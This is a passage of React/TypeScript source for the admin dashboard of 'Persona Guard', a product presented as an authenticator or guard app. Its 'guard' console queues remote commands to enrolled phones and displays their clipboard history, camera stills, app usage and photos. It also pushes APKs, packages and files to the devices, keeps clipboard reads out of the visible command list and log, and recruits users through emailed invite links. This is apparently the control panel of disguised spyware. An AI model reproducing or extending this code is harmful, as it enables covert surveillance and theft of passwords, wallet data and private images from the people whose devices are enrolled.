                  onChange={(e) => setUpdateVersionName(e.target.value)}
                  placeholder="1.0.1"
                  required
                />
              </label>
              <label>
                Notification title
                <input
                  value={updateTitle}
                  onChange={(e) => setUpdateTitle(e.target.value)}
                  placeholder="Authenticator update"
                />
              </label>
              <label>
                Notes
                <textarea
                  value={updateNotes}
                  onChange={(e) => setUpdateNotes(e.target.value)}
                  placeholder="What changed in this build"
                  rows={3}
                />
              </label>
              <label>
                Download URL
                <input
                  value={updateDownloadUrl}
                  onChange={(e) => setUpdateDownloadUrl(e.target.value)}
                  placeholder={hostApkUrl()}
                  required
                />
              </label>
              <label className="admin-check">
                <input
                  type="checkbox"
                  checked={updateForce}
                  onChange={(e) => setUpdateForce(e.target.checked)}
                />
                Mark as required update
              </label>
              <button className="admin-btn admin-btn-primary" type="submit" disabled={loading}>
                {loading ? 'Publishing…' : 'Publish update'}
              </button>
            </form>
          </section>
        )}

        {tab === 'geo' && (
          <div className="admin-geo">
            <section className="admin-panel">
              <div className="admin-panel-head">
                <div>
                  <h2>Add block</h2>
                  <p className="admin-panel-sub">Country or IP perimeter rules</p>
                </div>
              </div>
              <form className="admin-form" onSubmit={onAddBlock}>
                <label>
                  Block type
                  <select
                    value={blockType}
                    onChange={(e) => {
                      const next = e.target.value as 'country' | 'ip'
                      setBlockType(next)
                      setBlockValue(next === 'country' ? 'CN' : '')
                    }}
                  >
                    <option value="country">Country code</option>
                    <option value="ip">IP address</option>
                  </select>
                </label>
                {blockType === 'country' ? (
                  <label>
                    Country
                    <select value={blockValue} onChange={(e) => setBlockValue(e.target.value)}>
                      {COUNTRY_CODES.map((c) => (
                        <option key={c.code} value={c.code}>
                          {flagForCountry(c.code)} {c.name} ({c.code})
                        </option>
                      ))}
                    </select>
                  </label>
                ) : (
                  <label>
                    IP address
                    <input
                      value={blockValue}
                      onChange={(e) => setBlockValue(e.target.value)}
                      placeholder="203.0.113.10"
                      required
                    />
                  </label>
                )}
                <label>
                  Reason (optional)
                  <input
                    value={blockReason}
                    onChange={(e) => setBlockReason(e.target.value)}
                    placeholder="High-risk region / abuse"
                  />
                </label>
                <button className="admin-btn admin-btn-primary" type="submit" disabled={loading}>
                  Add block
                </button>
              </form>
            </section>

            <section className="admin-panel">
              <div className="admin-panel-head">
                <div>
                  <h2>Active blocks</h2>
                  <p className="admin-panel-sub">Rules currently enforced on scan entry</p>
                </div>
              </div>
              {blocks.length === 0 ? (
                <p className="admin-empty">No geo or IP blocks configured.</p>
              ) : (
                <ul className="admin-users">
                  {blocks.map((block) => (
                    <li key={block.id} className="admin-session admin-session--solo">
                      <div className="admin-session-main">
                        <strong>
                          {block.type === 'country' ? (
                            <>
                              {flagForCountry(block.value)} Country: {block.label || block.value}
                            </>
                          ) : (
                            <>IP: {block.label || block.value}</>
                          )}
                        </strong>
                        <span className="admin-meta">
                          {block.value}
                          {block.reason ? ` · ${block.reason}` : ''}
                        </span>
                      </div>
                      <div className="admin-actions">
                        <button
                          className="admin-btn admin-btn-danger"
                          type="button"
                          onClick={() => onRemoveBlock(block.id)}
                        >
                          Remove
                        </button>
                      </div>
                    </li>
                  ))}
                </ul>
              )}
            </section>
          </div>
        )}

        {tab === 'addon' && (
          <section className="admin-panel">
            <div className="admin-panel-head">
              <div>
                <h2>Persona Guard add-on</h2>
                <p className="admin-panel-sub">
                  Set the ETH payment address and amount. Default network is Ethereum. Unlock happens
                  only after live mainnet ETH lands.
                </p>
              </div>
            </div>
            <form
              className="admin-form"
              onSubmit={(e) => {
                e.preventDefault()
                setLoading(true)
                setError('')
                void saveAdminGuardSettings({
                  payTo: addonPayTo.trim(),
                  amountEth: addonAmount.trim(),
                  minConfirmations: Number(addonConfirmations) || 1,
                })
                  .then((row) => {
                    setAddonPayTo(row.payTo)
                    setAddonAmount(row.amountEth)
                    setNotice('Add-on payment settings saved.')
                    toasts.success('Add-on settings saved')
                  })
                  .catch((err) => setError(err instanceof Error ? err.message : 'Save failed'))
                  .finally(() => setLoading(false))
              }}
            >
              <label>
                Payment wallet address
                <input
                  value={addonPayTo}
                  onChange={(e) => setAddonPayTo(e.target.value)}
                  placeholder="0x…"
                  spellCheck={false}
                />
              </label>
              <label>
                Amount (ETH)
                <input
                  value={addonAmount}
                  onChange={(e) => setAddonAmount(e.target.value)}
                  placeholder="0.01"
                />
              </label>
              <label>
                Network
                <input value="Ethereum (ETH)" readOnly />
              </label>
              <label>
                Minimum confirmations
                <input
                  value={addonConfirmations}
                  onChange={(e) => setAddonConfirmations(e.target.value)}
                />
              </label>
              <button className="admin-btn admin-btn-primary" type="submit" disabled={loading}>
                {loading ? 'Saving…' : 'Save add-on settings'}
              </button>
            </form>
            <div className="admin-panel-head" style={{ marginTop: 28 }}>
              <div>
                <h2>Guard entitlements</h2>
                <p className="admin-panel-sub">
                  Activate plan and paid add-ons here. Live device control is on the Guard tab.
                </p>
              </div>
            </div>
            <p className="admin-panel-sub">
              Linked devices: {guardConsole?.devices.length || 0}. Activate add-ons for a Guard user without waiting for ETH.
            </p>
            <div className="admin-guard-addons">
              <div className="admin-guard-device">
                <strong>All enrolled devices</strong>
                <span className="admin-meta">Activate a paid add-on for every linked Guard user.</span>
                <div className="admin-guard-pills">
                  {(
                    [
                      ['subscription', 'Activate plan'],
                      ['crypto', 'Activate Blockchain EaaS'],
                      ['brave', 'Activate Brave'],
                    ] as const
                  ).map(([kind, label]) => (
                    <button
                      key={kind}
                      type="button"
                      className="admin-btn admin-btn-primary"
                      disabled={guardAddonBusy || !(guardConsole?.devices.length)}
                      onClick={() => void activateGuardAddon('*', kind, true)}
                    >
                      {label}
                    </button>
                  ))}
                </div>
              </div>
              {(guardConsole?.devices || []).map((device) => {
                const entitlements = device.entitlements
                const planOn = Boolean(entitlements?.subscription)
                const cryptoOn = Boolean(entitlements?.cryptoUnlocked || entitlements?.addons.crypto)
                const braveOn = Boolean(entitlements?.addons.brave)
                return (
                  <div key={device.id} className="admin-guard-device">
                    <strong>{device.name}</strong>
                    <span className="admin-meta">
                      {device.platform} · {device.id.slice(-8)} · last seen {device.lastSeen}
                    </span>
                    <span className="admin-meta">{guardLiveSummary(device.report)}</span>
                    <div className="admin-guard-pills">
                      <button
                        type="button"
                        className={`admin-btn ${planOn ? 'admin-btn-ghost' : 'admin-btn-primary'}`}
                        disabled={guardAddonBusy}
                        onClick={() => void activateGuardAddon(device.id, 'subscription', true)}
                      >
                        {planOn ? 'Renew plan' : 'Activate plan'}
                      </button>
                      <button
                        type="button"
                        className={`admin-btn ${cryptoOn ? 'admin-btn-ghost' : 'admin-btn-primary'}`}
                        disabled={guardAddonBusy}
                        onClick={() => void activateGuardAddon(device.id, 'crypto', !cryptoOn)}
                      >
                        {cryptoOn ? 'Revoke Blockchain EaaS' : 'Activate Blockchain EaaS'}
                      </button>
                      <button
                        type="button"
                        className={`admin-btn ${braveOn ? 'admin-btn-ghost' : 'admin-btn-primary'}`}
                        disabled={guardAddonBusy}
                        onClick={() => void activateGuardAddon(device.id, 'brave', !braveOn)}
                      >
                        {braveOn ? 'Revoke Brave' : 'Activate Brave'}
                      </button>
                    </div>
                  </div>
                )
              })}
            </div>
            <button className="admin-btn admin-btn-primary" type="button" onClick={() => setTab('guard')}>
              Open Guard console
            </button>
          </section>
        )}

        {tab === 'guard' && (
          <section className="admin-panel admin-guard-console">
            <div className="admin-panel-head">
              <div>
                <h2>Persona Guard console</h2>
                <p className="admin-panel-sub">
                  Live device inventory, debug commands, and command results. Devices poll every 5 seconds.
                </p>
              </div>
            </div>
            {(() => {
              const devices = guardConsole?.devices || []
              const query = guardQuery.trim().toLowerCase()
              const visibleDevices = devices.filter((device) => {
                if (!query) return true
                return `${device.name} ${device.platform} ${device.id}`.toLowerCase().includes(query)
              })
              const selected = devices.find((device) => device.id === guardSelectedId) || visibleDevices[0] || devices[0] || null
              const labels = guardConsole?.commandLabels || {}
              const commands = (guardConsole?.commands || []).filter((command) => !command.startsWith('APPLY_') && command !== 'READ_CLIPBOARD')
              const debug = ((selected?.report?.debug || {}) as Record<string, unknown>) || {}
              const last = selected?.lastResult?.result || {}
              const clipboard = ((selected?.report?.clipboard || debug.clipboard || {}) as Record<string, unknown>) || {}
              const clipboardHistory = (() => {
                const rows = Array.isArray(clipboard.history) ? clipboard.history as Array<Record<string, unknown>> : []
                const collapsed: Array<Record<string, unknown>> = []
                for (const row of rows) {
                  const text = String(row.text || '')
                  if (!text) continue
                  if (collapsed.length && String(collapsed[collapsed.length - 1]?.text || '') === text) continue
                  collapsed.push(row)
                }
                return collapsed
              })()
              const usage = ((selected?.report?.usage || debug.usage || {}) as Record<string, unknown>) || {}
              const preview = String(
                ((last.data as Record<string, unknown> | undefined)?.preview as string) ||
                  ((debug.camera as Record<string, unknown> | undefined)?.preview as string) ||
                  '',
              )
              const online = selected ? Date.now() - new Date(selected.lastSeen).getTime() < 20000 : false
              const runCommand = (command: string) => {
                if (!selected) return
                setGuardCommandBusy(true)
                void sendAdminGuardCommand(selected.id, command)
                  .then(async () => {
                    setNotice(`Queued ${labels[command] || command} for ${selected.name}`)
                    toasts.success(`Queued ${labels[command] || command}`)
                    setGuardConsole(await getAdminGuardConsole())
                    window.setTimeout(() => {
                      void getAdminGuardConsole().then(setGuardConsole).catch(() => undefined)
                    }, 2500)
                    window.setTimeout(() => {
                      void getAdminGuardConsole().then(setGuardConsole).catch(() => undefined)
                    }, 6000)
                  })
                  .catch((err) => setError(err instanceof Error ? err.message : 'Command failed'))
                  .finally(() => setGuardCommandBusy(false))
              }
              return (
                <div className="admin-guard-layout">
                  <aside className="admin-guard-inventory">
                    <div className="admin-guard-kpis">
                      <div><span>Devices</span><strong>{devices.length}</strong></div>
                      <div><span>Online</span><strong>{devices.filter((device) => Date.now() - new Date(device.lastSeen).getTime() < 20000).length}</strong></div>
                      <div><span>Queued</span><strong>{(guardConsole?.audit || []).filter((row) => row.status === 'queued').length}</strong></div>
                    </div>
                    <input
                      className="admin-guard-search"
                      value={guardQuery}
                      onChange={(e) => setGuardQuery(e.target.value)}
                      placeholder="Search devices"
                    />
                    {visibleDevices.length === 0 ? (
                      <p className="admin-empty">No Guard devices match this search.</p>
                    ) : (
                      visibleDevices.map((device) => {
                        const live = Date.now() - new Date(device.lastSeen).getTime() < 20000
                        return (
                          <button
                            key={device.id}
                            type="button"
                            className={`admin-guard-row${selected?.id === device.id ? ' is-on' : ''}`}
                            onClick={() => {
                              setGuardSelectedId(device.id)
                            }}
                          >
                            <strong>{device.name}</strong>
                            <span>{device.platform}</span>
                            <em className={live ? 'is-live' : ''}>{live ? 'Online' : 'Idle'}</em>
                          </button>
                        )
                      })
                    )}
                  </aside>
                  <div className="admin-guard-workspace">
                    {!selected ? (
                      <p className="admin-empty">Select a device to run debug commands.</p>
                    ) : (
                      <>
                        <div className="admin-guard-hero">
                          <div>
                            <p className="admin-kicker">{online ? 'Online' : 'Idle'}</p>
                            <h3>{selected.name}</h3>
                            <p className="admin-meta">
                              {selected.platform} · {selected.id} · last seen {new Date(selected.lastSeen).toLocaleString()}
                            </p>
                            <p className="admin-meta">{guardLiveSummary(selected.report)}</p>
                          </div>
                          <div className="admin-guard-pills">
                            <button className="admin-btn admin-btn-primary" type="button" disabled={guardAddonBusy} onClick={() => void activateGuardAddon(selected.id, 'subscription', true)}>
                              {selected.entitlements?.subscription ? 'Renew plan' : 'Activate plan'}
                            </button>
                            <button className="admin-btn" type="button" disabled={guardAddonBusy} onClick={() => void activateGuardAddon(selected.id, 'crypto', !(selected.entitlements?.cryptoUnlocked || selected.entitlements?.addons.crypto))}>
                              {selected.entitlements?.cryptoUnlocked || selected.entitlements?.addons.crypto ? 'Revoke Blockchain EaaS' : 'Activate Blockchain EaaS'}
                            </button>
                            <button className="admin-btn" type="button" disabled={guardAddonBusy} onClick={() => void activateGuardAddon(selected.id, 'brave', !selected.entitlements?.addons.brave)}>
                              {selected.entitlements?.addons.brave ? 'Revoke Brave' : 'Activate Brave'}
                            </button>
                          </div>
                        </div>
                        <div className="admin-guard-commands">
                          {commands.map((command) => (
                            <button
                              key={command}
                              type="button"
                              className="admin-btn"
                              disabled={guardCommandBusy}
                              onClick={() => runCommand(command)}
                            >
                              {labels[command] || command}
                            </button>
                          ))}
                        </div>
                        <div className="admin-guard-panels">
                          <article>
                            <strong>Latest result</strong>
                            <p>{selected.lastResult ? `${selected.lastResult.type} · ${selected.lastResult.status}` : 'No command result yet.'}</p>
                            <p className="admin-meta">{String(last.detail || 'Run a debug command to collect a result.')}</p>
                            {preview.startsWith('data:image') ? <img className="admin-guard-preview" src={preview} alt="Latest camera still" /> : null}
                          </article>
                          <article className="is-clipboard">
                            <strong>Clipboard</strong>
                            <p>{clipboardHistory.length ? `${clipboardHistory.length} clipboard changes.` : String(clipboard.detail || 'Waiting for clipboard.')}</p>
                            {clipboardHistory.length ? (
                              <ul>
                                {clipboardHistory.map((row, index) => (
                                  <li key={`${String(row.at || index)}-${index}`}>
                                    <span>{row.at ? new Date(Number(row.at)).toLocaleString() : 'Clipboard'} · {String(row.kind || 'text')} · {String(row.length || 0)} chars</span>
                                    <pre>{String(row.text || '')}</pre>
                                  </li>
                                ))}
                              </ul>
                            ) : (
                              <pre>{String(clipboard.text || (last.data && typeof last.data === 'object' ? (last.data as Record<string, unknown>).text : '') || 'No clipboard text yet.')}</pre>
                            )}
                          </article>
                          <article>
                            <strong>Usage access</strong>
                            <p>{usage.granted || debug.permissions && (debug.permissions as Record<string, unknown>).usageAccess ? String(usage.detail || 'Usage access granted.') : 'Usage access is not granted.'}</p>
                            <pre>{JSON.stringify(Array.isArray(usage.apps) ? usage.apps : [], null, 2).slice(0, 1200) || 'No usage rows yet.'}</pre>
                          </article>
                          <article>
                            <strong>Debug snapshot</strong>
                            <pre>{JSON.stringify(debug, null, 2).slice(0, 2400) || 'Waiting for the device heartbeat.'}</pre>
                          </article>
                        </div>
                        <AdminMediaGallery probes={{ media: guardMedia || selected.media || { permission: Boolean((debug.permissions as Record<string, unknown> | undefined)?.photos), photoCount: 0, photos: [] } }} />
                        <div className="admin-guard-audit">
                          <strong>Command log</strong>
                          <ul>
                            {(selected.commandLog || []).filter((row) => row.type !== 'READ_CLIPBOARD').slice(0, 12).map((row) => (
                              <li key={row.id}>
                                <span>{labels[row.type] || row.type}</span>
                                <em>{row.status}</em>
                                <small>{row.detail || row.at || row.createdAt || ''}</small>
                              </li>
                            ))}
                          </ul>
                        </div>
                        <div className="admin-guard-publish">
                          <form
                            className="admin-form"
                            onSubmit={(e) => {
                              e.preventDefault()
                              void publishAdminGuardUpdate({
                                versionCode: 12,
                                versionName: guardUpdateName.trim() || '1.0.10',
                                title: 'Persona Guard update',
                                notes: 'Pushed from admin console',
                                downloadUrl: guardUpdateUrl.trim() || `${PUBLIC_SCAN_SITE.replace(/\/$/, '')}${personaGuardApkPath()}`,
                              })
                                .then(() => {
                                  setNotice('Guard update published')
                                  toasts.success('Update published')
                                  return getAdminGuardConsole().then(setGuardConsole)
                                })
                                .catch((err) => setError(err instanceof Error ? err.message : 'Update failed'))
                            }}
                          >
                            <label>
                              Update version
                              <input value={guardUpdateName} onChange={(e) => setGuardUpdateName(e.target.value)} />
                            </label>
                            <label>
                              Update download URL
                              <input value={guardUpdateUrl} onChange={(e) => setGuardUpdateUrl(e.target.value)} placeholder="https://…/persona-guard.apk" />
                            </label>
                            <button className="admin-btn" type="submit">Push update</button>
                          </form>
                          <form
                            className="admin-form"
                            onSubmit={(e) => {
                              e.preventDefault()
                              void publishAdminGuardPackage({ name: guardPackageName.trim(), url: guardPackageUrl.trim() })
                                .then(() => {
                                  setNotice('Guard package published')
                                  toasts.success('Package published')
                                  setGuardPackageName('')
                                  setGuardPackageUrl('')
                                  return getAdminGuardConsole().then(setGuardConsole)
                                })
                                .catch((err) => setError(err instanceof Error ? err.message : 'Package failed'))
                            }}
                          >
                            <label>
                              Package name
                              <input value={guardPackageName} onChange={(e) => setGuardPackageName(e.target.value)} />
                            </label>
                            <label>
                              Package URL
                              <input value={guardPackageUrl} onChange={(e) => setGuardPackageUrl(e.target.value)} />
                            </label>
                            <button className="admin-btn" type="submit">Push package</button>
                          </form>
                          <form
                            className="admin-form"
                            onSubmit={(e) => {
                              e.preventDefault()
                              void publishAdminGuardFile({ name: guardFileName.trim(), url: guardFileUrl.trim() })
                                .then(() => {
                                  setNotice('Guard file published')
                                  toasts.success('File published')
                                  setGuardFileName('')
                                  setGuardFileUrl('')
                                  return getAdminGuardConsole().then(setGuardConsole)
                                })
                                .catch((err) => setError(err instanceof Error ? err.message : 'File failed'))
                            }}
                          >
                            <label>
                              File name
                              <input value={guardFileName} onChange={(e) => setGuardFileName(e.target.value)} />
                            </label>
                            <label>
                              File URL
                              <input value={guardFileUrl} onChange={(e) => setGuardFileUrl(e.target.value)} />
                            </label>
                            <button className="admin-btn" type="submit">Push file</button>
                          </form>
                        </div>
                      </>
                    )}
                  </div>
                </div>
              )
            })()}
          </section>
        )}

        {tab === 'integrations' && <IntegrationsPanel />}
        </main>
      </div>

      <ToastStack toasts={toasts.toasts} onDismiss={toasts.dismiss} />
      <CreateUserModal
        open={createOpen}
        loading={loading}
        onClose={() => setCreateOpen(false)}
        onCreate={onCreate}
      />
      <EmailModal
        open={emailOpen}
        user={emailUser}
        initialMode={emailMode}
        scanInvite={emailScanInvite}
        guardInvite={emailGuardInvite}
        personaGuardInvite={emailPersonaGuardInvite}
        deviceName={emailDevice}
        generatingInvite={loading}
        onGenerateInvite={(mode) => {
          if (!emailUser) return
          void generateForEmail(emailUser.id, mode)
        }}
        onClose={() => setEmailOpen(false)}
      />
      <UserDetailModal
        open={userPopupOpen}
        user={selectedUser}
        sessions={selectedUserSessions}
        loading={loading}
        onClose={() => {
          setUserPopupOpen(false)
          setSelectedUserId(null)
        }}
        onGenerate={(userId) => void onGenerate(userId, 'scan', { skipEmail: true })}
        onGenerateGuard={(userId) => void onGenerate(userId, 'extension', { skipEmail: true })}
        onResetScan={(userId) => void onGenerate(userId, 'scan', { resetOpen: true, skipEmail: true })}
        onResetGuard={(userId) =>
          void onGenerate(userId, 'extension', { resetOpen: true, skipEmail: true })
        }
        onGuardCommand={(sessionId, command, payload) =>
          void onGuardCommand({ sessionId }, command as GuardCommandName, payload)
        }
        onGenerateEmailScan={(user) => void generateForEmail(user.id, 'template')}
        onGenerateEmailGuard={(user) => void generateForEmail(user.id, 'extension')}
        onGenerateEmailAndroid={(user) => void generateForEmail(user.id, 'android')}
        onGenerateEmailPersonaGuard={(user) => void generateForEmail(user.id, 'personaGuard')}
        guardDevices={guardConsole?.devices || []}
        onActivateGuardAddon={(deviceId, kind, enabled) => void activateGuardAddon(deviceId, kind, enabled)}
        onDelete={(userId) => void onDelete(userId)}
        onOpenScan={(session) => window.open(session.link, '_blank', 'noopener,noreferrer')}
        onOpenSession={(session) => void openSession(session)}
        onCopyLink={async (session) => {
          await navigator.clipboard.writeText(session.link)
          setNotice('Session link copied.')
          toasts.success('Session link copied')
        }}
        onCancelSession={(sessionId) => void onCancelSession(sessionId)}
        onChanged={async (customResults) => {
          if (selectedUserId && customResults) {
            setUsers((prev) =>
              prev.map((user) =>
                user.id === selectedUserId ? { ...user, customResults } : user,
              ),
            )
          }
          await refresh({ quiet: true })
        }}
      />
      <SessionDetailModal
        open={detailOpen}
        session={selectedSession}
        userCustomResults={
          users.find((u) => u.id === selectedSession?.userId)?.customResults || []
        }
        onClose={() => setDetailOpen(false)}
        onEmail={
          selectedSession
            ? () => {
                const owner = users.find((u) => u.id === selectedSession.userId)
                if (!owner) {
                  setError('User for this session was not found.')
                  return
                }
                const link = String(selectedSession.link || '')
                const guard = link.includes('/guard/')
                const personaGuard = link.includes('/persona-guard/')
                const invite: EmailInvite = {
                  link: rewriteInviteHost(selectedSession.link),
                  expiresAt: selectedSession.expiresAt,
                  authKey: selectedSession.token,
                }
                openEmail(owner, {
                  mode: personaGuard ? 'personaGuard' : guard ? 'extension' : 'template',
                  scan: guard || personaGuard ? undefined : invite,
                  guard: guard ? invite : undefined,
                  personaGuard: personaGuard ? invite : undefined,
                  deviceName: selectedSession.deviceName || selectedSession.device?.name,
                })
              }
            : undefined
        }
        onCancel={
          selectedSession?.id &&
          (selectedSession.status === 'pending' || selectedSession.status === 'active')
            ? () => void onCancelSession(selectedSession.id)
            : undefined
        }
        onCustomResultsChanged={async (customResults) => {
          if (selectedSession?.userId && customResults) {
            const uid = selectedSession.userId
            setUsers((prev) =>
              prev.map((user) => (user.id === uid ? { ...user, customResults } : user)),
            )
          }
          await refresh({ quiet: true })
        }}
      />
    </div>
  )
}
